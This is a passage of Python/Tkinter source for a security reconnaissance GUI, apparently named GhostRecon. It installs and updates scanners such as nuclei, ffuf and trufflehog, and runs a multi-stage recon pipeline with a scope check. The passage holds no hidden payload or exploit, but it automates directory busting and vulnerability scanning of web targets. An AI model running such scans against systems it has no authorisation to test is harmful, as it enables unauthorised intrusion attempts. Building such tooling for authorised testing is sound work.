        missing = [name for name in self.TOOLS if not self.has_tool(name)]
        if not missing:
            ttk.Label(list_frame, text="✅ All tools are already installed.").pack(anchor="w")
        for name in missing:
            method, cmd = self.INSTALL.get(name, (None, None))
            row = ttk.Frame(list_frame)
            row.pack(fill="x", pady=1)
            # go/pip are auto-installable; a missing Go gets bootstrapped on demand,
            # so Go tools are selectable even before Go is present.
            installable = method in ("go", "pip")
            var = tk.BooleanVar(value=installable)
            self._install_vars[name] = (var, method, cmd)
            cb = ttk.Checkbutton(row, variable=var, text=f"{name}")
            cb.pack(side="left")
            if name == "amass":
                hint = "opt-in only — " + ("needs sudo — run in a terminal"
                                           if method == "apt" else cmd)
            elif method == "apt":
                hint = "needs sudo — run in a terminal"
            elif method == "go" and not have_go:
                hint = "needs Go (fetched automatically)"
            elif cmd is None:
                hint = "no known installer"
            else:
                hint = cmd
            if not installable:
                cb.state(["disabled"])
            ttk.Label(row, text=f"   {hint}", foreground=t["tab_fg"]).pack(side="left")

        out = tk.Text(win, height=14, wrap=tk.WORD, state="disabled",
                      font=("Courier New", 9), bg=t["text_bg"], fg=t["text_fg"],
                      insertbackground=t["text_fg"], relief=tk.FLAT)
        out.pack(fill="both", expand=True, padx=12, pady=10)

        btnrow = ttk.Frame(win)
        btnrow.pack(fill="x", padx=12, pady=(0, 12))
        install_btn = ttk.Button(btnrow, text="Install Selected")
        install_btn.pack(side="right")
        retry_btn = ttk.Button(btnrow, text="⟳ Retry failed (apply fixes)")
        retry_btn.pack(side="right", padx=6)
        ttk.Button(btnrow, text="Close", command=win.destroy).pack(side="right", padx=6)

        # Failures persist on self so a reopened dialog can still retry them.
        if not hasattr(self, "_install_failures"):
            self._install_failures = {}   # name -> {method, cmd, rem}

        def append(text):
            win.after(0, lambda: (out.config(state="normal"), out.insert(tk.END, text),
                                  out.see(tk.END), out.config(state="disabled")))

        def set_running(flag):
            install_btn.config(state=(tk.DISABLED if flag else tk.NORMAL))
            fixable = any(d.get("rem") and d["rem"].get("cmd")
                          for d in self._install_failures.values())
            retry_btn.config(state=(tk.NORMAL if (not flag and fixable) else tk.DISABLED))

        def stream(command, sink=None):
            """Run a shell command, streaming output into the log (and optionally
            collecting it for diagnosis). Returns the exit code."""
            try:
                proc = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE,
                                        stderr=subprocess.STDOUT, text=True, bufsize=1)
            except Exception as e:
                append(f"[ERROR] could not start: {e}\n")
                if sink is not None:
                    sink.append(str(e))
                return 1
            for line in proc.stdout:
                append(line)
                if sink is not None:
                    sink.append(line)
            proc.wait()
            return proc.returncode

        def run_one(name, method, cmd, rem=None):
            """Install one tool, optionally applying a diagnosed remediation.
            Records/clears the failure and returns True on success."""
            if rem and rem.get("pre"):
                append(f"\n--- preparing prerequisite for {name} ---\n")
                stream(rem["pre"])
                if rem.get("pre_go"):
                    gb = self._go_bin_dir()
                    if os.path.isdir(gb) and gb not in os.environ.get("PATH", ""):
                        os.environ["PATH"] = gb + os.pathsep + os.environ.get("PATH", "")
                        append(f"    ↳ added {gb} to PATH for this session\n")
            runcmd = (rem or {}).get("cmd") or cmd
            if not runcmd:
                append(f"\n=== {name}: no automatic installer — manual step required ===\n")
                return False
            append(f"\n=== Installing {name} ===\n$ {runcmd}\n")
            captured = []
            stream(runcmd, captured)
            self._ensure_user_bin_path()
            if self.has_tool(name):
                append(f"[OK] {name} installed.\n")
                self._install_failures.pop(name, None)
                return True
            # Failed: diagnose what the tool actually needs and remember it.
            diag = self._diagnose_install(name, method, runcmd, "".join(captured))
            self._install_failures[name] = {"method": method, "cmd": cmd, "rem": diag}
            append(f"[FAILED] {name} — not found after install.\n")
            if diag and diag.get("why"):
                append(f"    ↳ diagnosis: {diag['why']}\n")
                append("    ↳ Click '⟳ Retry failed (apply fixes)' below.\n"
                       if diag.get("cmd")
                       else "    ↳ This needs a manual step (above); auto-retry isn't available.\n")
            return False

        def run_jobs(jobs, header=None):
            """jobs: list of (name, method, cmd, rem). Runs in a worker thread."""
            win.after(0, lambda: set_running(True))

            def worker():
                if header:
                    append(header)
                for name, method, cmd, rem in jobs:
                    run_one(name, method, cmd, rem)
                append("\nDone.\n")
                if self._install_failures:
                    fixable = [n for n, d in self._install_failures.items()
                               if d.get("rem") and d["rem"].get("cmd")]
                    append(f"{len(self._install_failures)} still missing: "
                           f"{', '.join(sorted(self._install_failures))}.\n")
                    if fixable:
                        append(f"    → '⟳ Retry failed (apply fixes)' can auto-fix: "
                               f"{', '.join(sorted(fixable))}\n")
                win.after(0, lambda: set_running(False))
                self.update_status("Tool installation finished.")

            threading.Thread(target=worker, daemon=True).start()

        def do_install():
            chosen = [(n, m, c) for n, (v, m, c) in self._install_vars.items()
                      if v.get() and c]
            if not chosen:
                append("Nothing selected.\n")
                return
            run_jobs([(n, m, c, None) for n, m, c in chosen])

        def do_retry():
            jobs = [(n, d["method"], d["cmd"], d["rem"])
                    for n, d in self._install_failures.items()
                    if d.get("rem") and d["rem"].get("cmd")]
            if not jobs:
                append("No auto-fixable failures to retry.\n")
                return
            run_jobs(jobs, header="\n########## RETRY WITH DIAGNOSED FIXES ##########\n")

        install_btn.config(command=do_install)
        retry_btn.config(command=do_retry)
        # Reflect any failures carried over from a previous dialog session.
        set_running(False)
        if self._install_failures:
            fixable = [n for n, d in self._install_failures.items()
                       if d.get("rem") and d["rem"].get("cmd")]
            if fixable:
                append(f"Previous session left fixable failures: {', '.join(sorted(fixable))}.\n"
                       "Click '⟳ Retry failed (apply fixes)' to apply the diagnosed fixes.\n")

    # ------------------------------------------------------------------ #
    # Settings: nuclei engine / template updates
    # ------------------------------------------------------------------ #
    NUCLEI_GO_PKG = "github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest"

    def _nuclei_install_source(self, path):
        """How this nuclei binary was installed -> how it must be updated.
        Distro builds (Kali's apt package) strip nuclei's self-updater (-up),
        and overwriting an apt-owned binary would fight the package manager."""
        real = os.path.realpath(path)
        if real.startswith(os.path.expanduser("~/go/bin")):
            return "go"
        try:
            if subprocess.run(["dpkg", "-S", real], capture_output=True,
                              timeout=10).returncode == 0:
                return "apt"
        except (OSError, subprocess.TimeoutExpired):
            pass
        return "self"   # official release binary: has -up

    def update_nuclei_engine(self):
        path = shutil.which("nuclei")
        if not path:
            messagebox.showwarning("nuclei", "nuclei is not installed. Use Settings → "
                                             "Install missing tools first.")
            return
        source = self._nuclei_install_source(path)
        steps = [("Current version", [path, "-version"])]
        if source == "apt":
            if not (shutil.which("pkexec") and os.environ.get("DISPLAY")):
                messagebox.showinfo(
                    "nuclei (apt package)",
                    f"{path} is managed by apt, which needs root. Run in a terminal:\n\n"
                    "sudo apt update && sudo apt install --only-upgrade nuclei")
                return
            # pkexec pops the desktop's graphical password prompt
            steps.append(("Upgrading apt package (you'll be asked for your password)",
                          ["pkexec", "sh", "-c",
                           "apt-get update && apt-get install -y --only-upgrade nuclei"]))
        elif source == "go":
            if not self.has_tool("go"):
                messagebox.showwarning("nuclei", "nuclei was installed with Go, but 'go' "
                                                 "is not on PATH.")
                return
            steps.append(("Rebuilding with go install", ["go", "install", "-v",
                                                         self.NUCLEI_GO_PKG]))
        else:
            steps.append(("Self-updating", [path, "-up"]))
        steps.append(("New version", [path, "-version"]))
        self._run_steps_dialog(f"Update nuclei engine ({source} install)", steps)

    def update_nuclei_templates(self):
        path = shutil.which("nuclei")
        if not path:
            messagebox.showwarning("nuclei", "nuclei is not installed. Use Settings → "
                                             "Install missing tools first.")
            return
        # Templates live in the user's home -- no root needed, any install type.
        self._run_steps_dialog("Update nuclei templates", [
            ("Installed templates", [path, "-tv"]),
            ("Downloading latest templates", [path, "-ut"]),
            ("Templates now", [path, "-tv"]),
        ])

    def _run_steps_dialog(self, title, steps):
        """Run commands one after another in a log window, streaming output."""
        win = tk.Toplevel(self.master)
        win.title(title)
        win.geometry("760x420")
        t = THEMES[self.theme_name]
        win.configure(bg=t["bg"])
        ttk.Label(win, text=title, font=("Helvetica", 13, "bold")
                  ).pack(anchor="w", padx=12, pady=(12, 4))
        out = tk.Text(win, wrap=tk.WORD, state="disabled", font=("Courier New", 9),
                      bg=t["text_bg"], fg=t["text_fg"], relief=tk.FLAT)
        out.pack(fill="both", expand=True, padx=12, pady=6)
        close = ttk.Button(win, text="Close", command=win.destroy, state=tk.DISABLED)
        close.pack(anchor="e", padx=12, pady=(0, 12))

        def append(text):
            def _do():
                if out.winfo_exists():
                    out.config(state="normal")
                    out.insert(tk.END, text)
                    out.see(tk.END)
                    out.config(state="disabled")
            win.after(0, _do)

        def worker():
            ok = True
            for label, cmd in steps:
                append(f"\n=== {label} ===\n$ {' '.join(cmd)}\n")
                try:
                    proc = subprocess.Popen(cmd, stdout=subprocess.PIPE,
                                            stderr=subprocess.STDOUT, text=True, bufsize=1)
                    for line in proc.stdout:
                        append(strip_ansi(line))
                    proc.wait()
                except OSError as e:
                    append(f"[!] {e}\n")
                    ok = False
                    break
                if proc.returncode != 0:
                    # pkexec: 126 = password dialog dismissed, 127 = not authorized
                    hint = " (authentication cancelled or denied)" \
                        if cmd[0] == "pkexec" and proc.returncode in (126, 127) else ""
                    append(f"[!] Exited with code {proc.returncode}{hint}\n")
                    if label not in ("Current version", "Installed templates"):
                        ok = False
                        break
            append(f"\n{'[+] Done.' if ok else '[!] Update did not complete.'}\n")
            self.update_status(f"{title}: {'done' if ok else 'failed'}")
            win.after(0, lambda: close.config(state=tk.NORMAL) if close.winfo_exists() else None)

        threading.Thread(target=worker, daemon=True).start()

    # ------------------------------------------------------------------ #
    # Settings: update installed tools
    # ------------------------------------------------------------------ #
    # Each tool is updated the same way it was installed, detected from where
    # its binary actually lives -- never by guessing. Mixing methods (e.g.
    # `go install` over an apt binary) would leave two copies fighting on PATH.
    #   apt     : dpkg owns the file      -> apt-get install --only-upgrade (pkexec)
    #   go      : `go version -m` works   -> go install <pkg>@latest
    #   pipx    : lives in a pipx venv    -> pipx upgrade
    #   venv    : GhostRecon's shared venv-> venv pip install -U
    #   git     : GhostRecon git clone    -> git pull --ff-only
    #   release : trufflehog binary       -> re-download latest release
    UPDATE_TIMEOUT = 20

    def _sh(self, cmd, timeout=None):
        """Run a command quietly; return (returncode, stdout+stderr)."""
        try:
            r = subprocess.run(cmd, capture_output=True, text=True,
                               timeout=timeout or self.UPDATE_TIMEOUT,
                               shell=isinstance(cmd, str))
            return r.returncode, (r.stdout or "") + (r.stderr or "")
        except (OSError, subprocess.TimeoutExpired) as e:
            return 1, str(e)

    def _fetch_json(self, url):
        import urllib.request
        req = urllib.request.Request(url, headers={"User-Agent": "GhostRecon-updater",
                                                   "Accept": "application/json"})
        with urllib.request.urlopen(req, timeout=self.UPDATE_TIMEOUT) as r:
            return json.loads(r.read().decode())

    @staticmethod
    def _ver_tuple(v):
        """Loose numeric version key: 'v3.11.1' / '1.10.8-1' -> (3, 11, 1)."""
        v = re.sub(r'^[vV]', '', (v or "").strip()).split("-")[0].split("+")[0]
        return tuple(int(x) for x in re.findall(r'\d+', v)[:4])

    def _newer(self, latest, installed):
        try:
            return self._ver_tuple(latest) > self._ver_tuple(installed)
        except ValueError:
            return False

    @staticmethod
    def _goproxy_escape(module):
        # proxy.golang.org case-encodes uppercase letters as '!' + lowercase.
        return re.sub(r'[A-Z]', lambda m: "!" + m.group(0).lower(), module)

    def _tool_path(self, name):
        return self.pd_httpx_path() if name == "httpx" else shutil.which(name)

    def _detect_install(self, name):
        """Work out how `name` was installed and its installed version.
        Returns a dict: {name, method, path, installed, + method-specific keys}."""
        path = self._tool_path(name)
        info = {"name": name, "method": "unknown", "path": path, "installed": "?"}
        if not path:
            return None
        real = os.path.realpath(path)
        grt = os.path.expanduser(self.GR_TOOLS_DIR)
        pipx_root = os.path.expanduser("~/.local/share/pipx/venvs") + os.sep

        # GhostRecon git-clone tools: ~/.local/bin/<cmd> is a sh wrapper -> clone dir
        try:
            with open(real, "rb") as f:
                head = f.read(400).decode(errors="replace")
        except OSError:
            head = ""
        # The wrapper names the venv python first, then the clone's entry script.
        clones = [c for c in re.findall(re.escape(grt) + r'/([^/"]+)/', head)
                  if c != ".venv"]
        if head.startswith("#!/bin/sh") and clones:
            d = os.path.join(grt, clones[0])
            if os.path.isdir(os.path.join(d, ".git")):
                rc, out = self._sh(["git", "-C", d, "log", "-1", "--format=%h %cs"])
                info.update(method="git", dir=d,
                            installed=out.strip() if rc == 0 else "?")
                return info

        if real.startswith(pipx_root):
            venv = real[len(pipx_root):].split(os.sep)[0]
            rc, out = self._sh(["pipx", "list", "--json"])
            try:
                meta = json.loads(out)["venvs"][venv]["metadata"]["main_package"]
                info.update(method="pipx", venv=venv, pkg=meta["package"],
                            installed=meta["package_version"])
            except (ValueError, KeyError):
                info.update(method="pipx", venv=venv, pkg=venv)
            return info

        if real.startswith(os.path.join(grt, ".venv") + os.sep):
            pkg = self.PIP_PKG.get(name, (name, None))[0]
            rc, out = self._sh([os.path.join(grt, ".venv/bin/pip"), "show", pkg])
            mv = re.search(r'^Version:\s*(\S+)', out, re.M)
            info.update(method="venv", pkg=pkg, installed=mv.group(1) if mv else "?")
            return info

        rc, out = self._sh(["dpkg", "-S", real])
        if rc == 0 and ":" in out:
            pkg = out.split(":")[0].strip().split(",")[0]
            rc, pol = self._sh(["apt-cache", "policy", pkg])
            mi = re.search(r'Installed:\s*(\S+)', pol)
            mc = re.search(r'Candidate:\s*(\S+)', pol)
            info.update(method="apt", pkg=pkg, installed=mi.group(1) if mi else "?",
                        candidate=mc.group(1) if mc else None)
            return info

        if self.has_tool("go"):
            rc, out = self._sh(["go", "version", "-m", real])
            mp = re.search(r'^\s*path\s+(\S+)', out, re.M)
            mm = re.search(r'^\s*mod\s+(\S+)\s+(\S+)', out, re.M)
            if rc == 0 and mp and mm:
                info.update(method="go", gopkg=mp.group(1), module=mm.group(1),
                            installed=mm.group(2), bindir=os.path.dirname(real))
                return info

        if name == "trufflehog":
            rc, out = self._sh([real, "--version"])
            mv = re.search(r'(\d+\.\d+\.\d+)', out)
            info.update(method="release", installed=mv.group(1) if mv else "?")
        return info

    def _latest_version(self, info):
        """Fill info['latest'] and info['update'] (True/False/None=unknown)."""
        m = info["method"]
        try:
            if m == "apt":
                info["latest"] = info.get("candidate") or "?"
                if info["latest"] in ("?", "(none)"):
                    info["update"] = None
                else:
                    rc, _ = self._sh(["dpkg", "--compare-versions", info["installed"],
                                      "lt", info["latest"]])
                    info["update"] = rc == 0
            elif m == "go":
                d = self._fetch_json("https://proxy.golang.org/%s/@latest"
                                     % self._goproxy_escape(info["module"]))
                info["latest"] = d.get("Version", "?")
                info["update"] = (None if info["installed"] in ("(devel)", "?")
                                  else self._newer(info["latest"], info["installed"]))
            elif m in ("pipx", "venv"):
                d = self._fetch_json(f"https://pypi.org/pypi/{info['pkg']}/json")
                info["latest"] = d["info"]["version"]
                info["update"] = self._newer(info["latest"], info["installed"])
            elif m == "git":
                rc, url = self._sh(["git", "-C", info["dir"], "remote", "get-url", "origin"])
                rc2, out = self._sh(["git", "ls-remote", url.strip(), "HEAD"])
                remote = out.split()[0][:7] if rc2 == 0 and out.strip() else "?"
                info["latest"] = remote
                info["update"] = (None if remote == "?"
                                  else not info["installed"].startswith(remote))
            elif m == "release":
                d = self._fetch_json("https://api.github.com/repos/trufflesecurity/"
                                     "trufflehog/releases/latest")
                info["latest"] = d.get("tag_name", "?")
                info["update"] = self._newer(info["latest"], info["installed"])
            else:
                info["latest"], info["update"] = "—", None
        except Exception as e:   # network / API hiccup: report, don't crash
            info["latest"], info["update"] = "check failed", None
            info["error"] = str(e)
        return info

    def _update_command(self, info):
        """Shell command that updates one non-apt tool in place (apt is batched)."""
        m = info["method"]
        if m == "go":
            return (f'GOBIN={shlex.quote(info["bindir"])} '
                    f'go install -v {shlex.quote(info["gopkg"])}@latest')
        if m == "pipx":
            return f'pipx upgrade {shlex.quote(info["venv"])}'
        if m == "venv":
            pip = os.path.join(os.path.expanduser(self.GR_TOOLS_DIR), ".venv/bin/pip")
            return f'{shlex.quote(pip)} install -U {shlex.quote(info["pkg"])}'
        if m == "git":
            return f'git -C {shlex.quote(info["dir"])} pull --ff-only'
        if m == "release":
            return GR_TRUFFLEHOG_INSTALL
        return None

    @staticmethod
    def _apt_lists_age():
        """Days since apt's package lists were last refreshed (None if unknown)."""
        try:
            d = "/var/lib/apt/lists"
            newest = max(os.path.getmtime(os.path.join(d, f)) for f in os.listdir(d)
                         if f.endswith(("Release", "InRelease", "Packages")))
            return (time.time() - newest) / 86400
        except (OSError, ValueError):
            return None

    def open_update_dialog(self):
        win = tk.Toplevel(self.master)
        win.title("Update Installed Tools")
        win.geometry("900x640")
        t = THEMES[self.theme_name]
        win.configure(bg=t["bg"])

        ttk.Label(win, text="Update installed tools",
                  font=("Helvetica", 14, "bold")).pack(anchor="w", padx=12, pady=(12, 2))
        ttk.Label(win, wraplength=870, text=(
            "Each tool is updated the same way it was installed (apt, go, pipx, venv, "
            "git or release binary). apt updates ask for your password once.")
                  ).pack(anchor="w", padx=12)
        age = self._apt_lists_age()
        apt_note = ttk.Label(win, foreground=t["tab_fg"], wraplength=870, text=(
            "apt package lists: unknown age" if age is None else
            f"apt package lists last refreshed {age:.0f} day(s) ago"
            + (" — stale; apt's 'Latest' may be behind. Updating refreshes them "
               "first, or use 'Refresh apt lists'." if age > 7 else ".")))
        apt_note.pack(anchor="w", padx=12, pady=(2, 6))

        wrap = ttk.Frame(win)
        wrap.pack(fill="both", expand=True, padx=12)
        cols = ("sel", "tool", "method", "installed", "latest", "status")
        tree = ttk.Treeview(wrap, columns=cols, show="headings", height=12,
                            selectmode="none")
        for col, label, width, anchor in (("sel", "✓", 34, "center"),
                                          ("tool", "Tool", 110, "w"),
                                          ("method", "Method", 70, "center"),
                                          ("installed", "Installed", 190, "w"),
                                          ("latest", "Latest", 190, "w"),
                                          ("status", "Status", 150, "w")):
            tree.heading(col, text=label)
            tree.column(col, width=width, anchor=anchor, stretch=col in ("installed",
                                                                        "latest"))
        tree.pack(side="left", fill="both", expand=True)
        sb = ttk.Scrollbar(wrap, command=tree.yview)
        sb.pack(side="right", fill="y")
        tree["yscrollcommand"] = sb.set
        tree.tag_configure("update", foreground="#e67e22")
        tree.tag_configure("muted", foreground="#888888")

        out = tk.Text(win, height=10, wrap=tk.WORD, state="disabled",
                      font=("Courier New", 9), bg=t["text_bg"], fg=t["text_fg"],
                      insertbackground=t["text_fg"], relief=tk.FLAT)
        out.pack(fill="both", expand=False, padx=12, pady=8)

        btnrow = ttk.Frame(win)
        btnrow.pack(fill="x", padx=12, pady=(0, 12))
        check_btn = ttk.Button(btnrow, text="Check for updates")
        check_btn.pack(side="left")
        refresh_btn = ttk.Button(btnrow, text="Refresh apt lists")
        refresh_btn.pack(side="left", padx=6)
        ttk.Button(btnrow, text="Select all updates",
                   command=lambda: set_all(True)).pack(side="left")
        ttk.Button(btnrow, text="Select none",
                   command=lambda: set_all(False)).pack(side="left", padx=6)
        update_btn = ttk.Button(btnrow, text="Update selected")
        update_btn.pack(side="right")
        ttk.Button(btnrow, text="Close", command=win.destroy).pack(side="right", padx=6)

        infos = {}       # tool -> detected info
        checked = {}     # tool -> bool

        def ui(fn):
            win.after(0, lambda: fn() if win.winfo_exists() else None)

        def append(text):
            def _do():
                out.config(state="normal")
                out.insert(tk.END, text)
                out.see(tk.END)
                out.config(state="disabled")
            ui(_do)

        def busy(flag):
            def _do():
                for b in (check_btn, refresh_btn, update_btn):
                    b.config(state=tk.DISABLED if flag else tk.NORMAL)
            ui(_do)

        def render(name):
            i = infos[name]
            upd = i.get("update")
            status = ("checking…" if "latest" not in i else
                      "update available" if upd else
                      "up to date" if upd is False else
                      (i.get("error", "")[:40] or "can't tell") if i["method"] != "unknown"
                      else "unmanaged — update manually")
            mark = "☑" if checked.get(name) else ("☐" if upd else "")
            vals = (mark, name, i["method"], i["installed"], i.get("latest", "…"), status)
            tags = ("update",) if upd else (("muted",) if i["method"] == "unknown" else ())
            if tree.exists(name):
                tree.item(name, values=vals, tags=tags)
            else:
                tree.insert("", tk.END, iid=name, values=vals, tags=tags)

        def on_click(event):
            if tree.identify("region", event.x, event.y) != "cell":
                return
            name = tree.identify_row(event.y)
            if name and infos.get(name, {}).get("update"):
                checked[name] = not checked.get(name)
                render(name)
        tree.bind("<Button-1>", on_click)

        def set_all(value):
            for name, i in infos.items():
                if i.get("update"):
                    checked[name] = value
                    render(name)

        def do_check():
            busy(True)
            ui(lambda: tree.delete(*tree.get_children()))
            infos.clear()
            checked.clear()

            def worker():
                from concurrent.futures import ThreadPoolExecutor
                names = [n for n in self.TOOLS if self._tool_path(n)]
                append(f"Checking {len(names)} installed tools…\n")
                with ThreadPoolExecutor(max_workers=8) as pool:
                    detected = [d for d in pool.map(self._detect_install, names) if d]
                for d in detected:
                    infos[d["name"]] = d
                    ui(lambda n=d["name"]: render(n))
                with ThreadPoolExecutor(max_workers=8) as pool:
                    for d in pool.map(self._latest_version, detected):
                        if d.get("update"):
                            checked[d["name"]] = True
                        ui(lambda n=d["name"]: render(n))
                def sort_rows():   # updates first, then alphabetical
                    order = sorted(infos, key=lambda n: (not infos[n].get("update"), n))
                    for idx, n in enumerate(order):
                        if tree.exists(n):
                            tree.move(n, "", idx)
                ui(sort_rows)
                n_upd = sum(1 for d in detected if d.get("update"))
                n_fail = [d["name"] for d in detected if d.get("error")]
                append(f"{n_upd} update(s) available.\n")
                if n_fail:
                    append(f"Could not check: {', '.join(n_fail)} (network/API).\n")
                busy(False)
                self.update_status(f"Tool update check: {n_upd} update(s) available.")
            threading.Thread(target=worker, daemon=True).start()

        def stream(cmd):
            """Run a shell command, streaming output into the dialog log."""
            try:
                proc = subprocess.Popen(cmd, shell=isinstance(cmd, str),
                                        stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                        text=True, bufsize=1)
            except OSError as e:
                append(f"[!] {e}\n")
                return 1, ""
            buf = []
            for line in proc.stdout:
                line = strip_ansi(line)
                buf.append(line)
                append(line)
            proc.wait()
            return proc.returncode, "".join(buf)

        def can_pkexec():
            return bool(shutil.which("pkexec") and os.environ.get("DISPLAY"))

        def do_refresh_apt():
            if not can_pkexec():
                append("\nNo graphical sudo (pkexec) available. In a terminal run:\n"
                       "    sudo apt-get update\nthen click 'Check for updates'.\n")
                return
            busy(True)

            def worker():
                append("\n=== Refreshing apt package lists (password prompt) ===\n")
                rc, _ = stream(["pkexec", "apt-get", "update"])
                if rc in (126, 127):
                    append("[!] Authentication cancelled or denied.\n")
                busy(False)
                if rc == 0:
                    ui(lambda: apt_note.config(
                        text="apt package lists refreshed just now."))
                    ui(do_check)
            threading.Thread(target=worker, daemon=True).start()

        def do_update():
            chosen = [infos[n] for n, on in checked.items() if on]
            if not chosen:
                append("\nNothing selected — tick tools marked 'update available'.\n")
                return
            busy(True)

            def worker():
                apt_pkgs = sorted({i["pkg"] for i in chosen if i["method"] == "apt"})
                others = [i for i in chosen if i["method"] != "apt"]
                results = {}
                if apt_pkgs:
                    pk = " ".join(shlex.quote(p) for p in apt_pkgs)
                    inner = f"apt-get update && apt-get install -y --only-upgrade {pk}"
                    if can_pkexec():
                        append(f"\n=== apt: upgrading {', '.join(apt_pkgs)} "
                               "(password prompt) ===\n")
                        rc, _ = stream(["pkexec", "sh", "-c", inner])
                        if rc in (126, 127):
                            append("[!] Authentication cancelled or denied.\n")
                    else:
                        rc = 1
                        append("\nNo graphical sudo (pkexec). In a terminal run:\n"
                               f"    sudo sh -c '{inner}'\n")
                    for i in chosen:
                        if i["method"] == "apt":
                            results[i["name"]] = rc == 0
                for i in others:
                    cmd = self._update_command(i)
                    append(f"\n=== {i['name']} ({i['method']}) ===\n$ {cmd}\n")
                    rc, log = stream(cmd)
                    if rc != 0 and i["method"] == "go":
                        # Reuse the installer's diagnosis (e.g. module needs newer Go).
                        diag = self._diagnose_install(i["name"], "go", cmd, log)
                        if diag.get("pre"):
                            append(f"    ↳ {diag['why']}\n")
                            stream(diag["pre"])
                            gb = self._go_bin_dir()
                            os.environ["PATH"] = gb + os.pathsep + os.environ["PATH"]
                            rc, _ = stream(cmd)
                    results[i["name"]] = rc == 0
                append("\n=== Re-checking versions ===\n")
                for name in results:
                    fresh = self._detect_install(name)
                    if fresh:
                        infos[name] = self._latest_version(fresh)
                    checked[name] = False
                    ui(lambda n=name: render(n))
                    append(f"{'[OK]' if results[name] else '[FAILED]'} {name}: "
                           f"now {infos[name]['installed']}\n")
                busy(False)
                self.update_status("Tool updates finished.")
            threading.Thread(target=worker, daemon=True).start()

        check_btn.config(command=do_check)
        refresh_btn.config(command=do_refresh_apt)
        update_btn.config(command=do_update)
        do_check()

    # ------------------------------------------------------------------ #
    # Stage 1: Subdomains
    # ------------------------------------------------------------------ #
    # ------------------------------------------------------------------ #
    # One-Stop orchestrator
    # ------------------------------------------------------------------ #
    def _oneshot_apex(self, bare):
        """Best-effort registrable domain from a host. Returns None for an IP."""
        if IP_RE.match(bare):
            return None
        labels = bare.split(".")
        if len(labels) <= 2:
            return bare
        two_level = {"co.uk", "org.uk", "gov.uk", "ac.uk", "me.uk", "com.au",
                     "net.au", "org.au", "co.jp", "co.nz", "co.za", "com.br",
                     "com.mx", "co.in", "co.kr"}
        if ".".join(labels[-2:]) in two_level:
            return ".".join(labels[-3:])
        return ".".join(labels[-2:])

    def _oneshot_dirbust_cfg(self):
        """Build a minimal valid dirbust cfg from the Dir Busting page's wordlist
        settings. Returns None (skip) if no usable tool+wordlist is available."""
        dirb_wl = self.dirb_wordlist.get().strip()
        ffuf_wl = self.ffuf_wordlist.get().strip()
        use_ffuf = self.has_tool("ffuf") and os.path.isfile(ffuf_wl)
        use_dirb = self.has_tool("dirb") and os.path.isfile(dirb_wl)
        if not (use_ffuf or use_dirb):
            return None
        try:
            threads = max(1, int(self.db_threads.get()))
            rate = max(0, int(self.db_rate.get()))
        except (tk.TclError, ValueError):
            threads, rate = 20, 0
        return {
            "dirb": use_dirb, "ffuf": use_ffuf,
            "dirb_wl": dirb_wl, "ffuf_wl": ffuf_wl,
            "threads": threads, "rate": rate,
            "jitter": self.db_jitter.get(),
            "ua": BROWSER_UA if self.db_browser_ua.get() else None,
            "recursive": self.db_recursive.get(),
            # validated in start_oneshot before the pipeline launches
            "exts": self._parse_extensions(self.db_extensions.get()),
            "ext_bare": self.db_ext_bare.get(),
            # The Dir Busting page's filters. This used to be hard-coded with
            # auto-calibration OFF, so against a catch-all (soft-404) site
            # One-Stop reported every word in the list (4459 on common.txt).
            "fspec": self._dirbust_fspec(),
        }

    def start_oneshot(self):
        raw = self.os_target.get().strip()
        # lowercase the scheme + host only: URL paths are case-sensitive
        m = re.match(r'^((?:https?://)?[^/]*)(.*)$', raw, re.I)
        raw = m.group(1).lower() + m.group(2) if m else raw
        bare = re.sub(r'^https?://', '', raw).split("/")[0].split(":")[0]
        if not (raw and is_host(bare)):
            messagebox.showwarning("Input", "Enter a valid URL or domain, e.g. "
                                            "https://example.com or example.com")
            return
        if not self.scope_filter([bare], self.ro_output):
            messagebox.showwarning("Scope", f"{bare} is out of scope.")
            return
        if self.os_stage_vars["dirbust"].get():
            try:
                self._parse_extensions(self.db_extensions.get())
            except ValueError as e:
                self.os_adv.show()
                messagebox.showwarning("Extensions", f"Invalid dir busting extension: {e}\n"
                                       "Use a comma-separated list like .aspx,.html")
                return
            try:
                self._dirbust_fspec()
            except ValueError as e:
                self.db_adv.show()
                messagebox.showwarning("ffuf filters", f"Dir Busting page: {e}")
                return
        if not any(v.get() for v in self.os_stage_vars.values()):
            messagebox.showwarning("Stages", "Select at least one stage to run.")
            return
        self._launch(self.run_oneshot, self.ro_output, (raw,))

    def run_oneshot(self, raw):
        w = self.ro_output
        bare = re.sub(r'^https?://', '', raw).split("/")[0].split(":")[0]
        target_url = raw if re.match(r'^https?://', raw) else f"https://{bare}"
        apex = self._oneshot_apex(bare)
        try:
            lim = max(1, int(self.os_maxhosts.get()))
        except (tk.TclError, ValueError):
            lim = 10
        self._new_outdir(bare)
        hostport = re.sub(r'^https?://', '', raw).split("/")[0]
        ctx = {"bare": bare, "target_url": target_url, "apex": apex, "lim": lim,
               "hostport": hostport}

        enabled = [(k, lbl) for k, lbl, _d in self.ONESHOT_STAGES
                   if self.os_stage_vars[k].get()]
        self.append(w, "=" * 70 + "\n")
        self.append(w, f"  ONE-STOP RECON  →  {target_url}\n")
        self.append(w, f"  apex: {apex or '(IP — subdomain enum skipped)'}   "
                       f"cap: {lim}/stage   stages: {len(enabled)}\n")
        self.append(w, f"  results dir: {self.state['outdir']}\n")
        self.append(w, "=" * 70 + "\n")
        self._oneshot_drop_others(bare, apex, w)

        # Funnel every stage runner's output into this one log; the real recon
        # tabs are left untouched. Restored in `finally`.
        saved_outputs = dict(self.outputs)
        for k in list(self.outputs):
            self.outputs[k] = w
        done, failed, skipped = [], [], []
        try:
            for idx, (key, label) in enumerate(enabled, 1):
                if self.stop_requested:
                    self.append(w, "\n[!] Stopped by user — aborting remaining stages.\n")
                    break
                self.append(w, f"\n{'─' * 70}\n[{idx}/{len(enabled)}] {label}\n{'─' * 70}\n")
                self.update_status(f"One-Stop [{idx}/{len(enabled)}]: {label}")
                try:
                    status = self._oneshot_dispatch(key, ctx)
                    if status == "skip":
                        skipped.append(label)
                        self.append(w, f"[skip] {label}\n")
                    else:
                        done.append(label)
                except Exception as e:
                    failed.append(label)
                    self.append(w, f"[!] Stage error ({label}): {e}\n")
        finally:
            self.outputs.update(saved_outputs)

        self.append(w, "\n" + "=" * 70 + "\n  ONE-STOP SUMMARY\n" + "=" * 70 + "\n")
        self.append(w, f"  subdomains : {len(self.state.get('subdomains', []))}\n")
